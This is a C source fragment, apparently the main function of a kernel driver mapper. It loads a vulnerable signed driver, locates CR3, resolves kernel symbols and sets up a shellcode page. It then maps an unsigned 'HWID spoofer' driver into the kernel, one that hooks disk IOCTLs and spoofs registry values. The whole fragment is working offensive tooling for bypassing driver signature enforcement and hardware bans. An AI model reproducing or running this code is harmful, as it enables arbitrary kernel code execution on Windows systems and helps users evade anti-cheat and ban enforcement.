    /* Get full path for vulnerable driver */
    WCHAR vulnFull[MAX_PATH];
    if (GetFileAttributesW(vulnPath) == INVALID_FILE_ATTRIBUTES) {
        /* Try same directory as mapper */
        GetModuleFileNameW(NULL, vulnFull, MAX_PATH);
        PWCHAR slash = wcsrchr(vulnFull, L'\\');
        if (slash) {
            wcscpy_s(slash + 1, MAX_PATH - (slash + 1 - vulnFull), vulnPath);
            vulnPath = vulnFull;
        }
    }

    printf("[*] Driver:     %ls\n", driverPath);
    printf("[*] Vuln driver: %ls\n", vulnPath);

    /* Step 1: Load vulnerable driver */
    printf("\n[1] Loading vulnerable driver...\n");
    if (!LoadDriver(vulnPath, VULN_SERVICE_NAME)) {
        printf("[-] Cannot load vulnerable driver\n");
        printf("    Error: %lu\n", GetLastError());
        printf("    Make sure %ls exists and is a valid signed driver.\n", vulnPath);
        return 1;
    }
    printf("[+] Vulnerable driver loaded\n");

    /* Step 2: Open device */
    g_hDevice = CreateFileW(VULN_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, 0, NULL);
    if (g_hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open device %ls (err=%lu)\n",
            VULN_DEVICE_NAME, GetLastError());
        UnloadDriver(VULN_SERVICE_NAME);
        return 1;
    }
    printf("[+] Device handle acquired\n");

    /* Step 3: Find DTB (CR3) */
    printf("\n[2] Finding page directory base...\n");
    g_DTB = GetDirectoryTableBase();
    if (!g_DTB) {
        printf("[-] Cannot find DTB\n");
        CloseHandle(g_hDevice);
        UnloadDriver(VULN_SERVICE_NAME);
        return 1;
    }

    /* Step 4: Resolve kernel symbols */
    printf("\n[3] Resolving kernel symbols...\n");
    if (!ResolveKernelSymbols()) {
        CloseHandle(g_hDevice);
        UnloadDriver(VULN_SERVICE_NAME);
        return 1;
    }

    /* Step 5: Setup shellcode page */
    printf("\n[4] Setting up kernel execution...\n");
    if (!SetupShellcode()) {
        CloseHandle(g_hDevice);
        UnloadDriver(VULN_SERVICE_NAME);
        return 1;
    }

    /* Step 6: Map driver */
    printf("\n[5] Mapping driver to kernel...\n");
    BOOL ok = MapDriverToKernel(driverPath, NULL);

    /* Cleanup */
    printf("\n[6] Cleaning up...\n");
    CloseHandle(g_hDevice);
    UnloadDriver(VULN_SERVICE_NAME);

    if (ok) {
        printf("\n========================================\n");
        printf("  HWID spoofer loaded into kernel!\n");
        printf("  Disk IOCTL hooks active.\n");
        printf("  Registry spoofs applied.\n");
        printf("  Reboot to verify with CHECK-HWID.\n");
        printf("========================================\n");
    } else {
        printf("\n[-] Mapping failed.\n");
    }

    return ok ? 0 : 1;
}
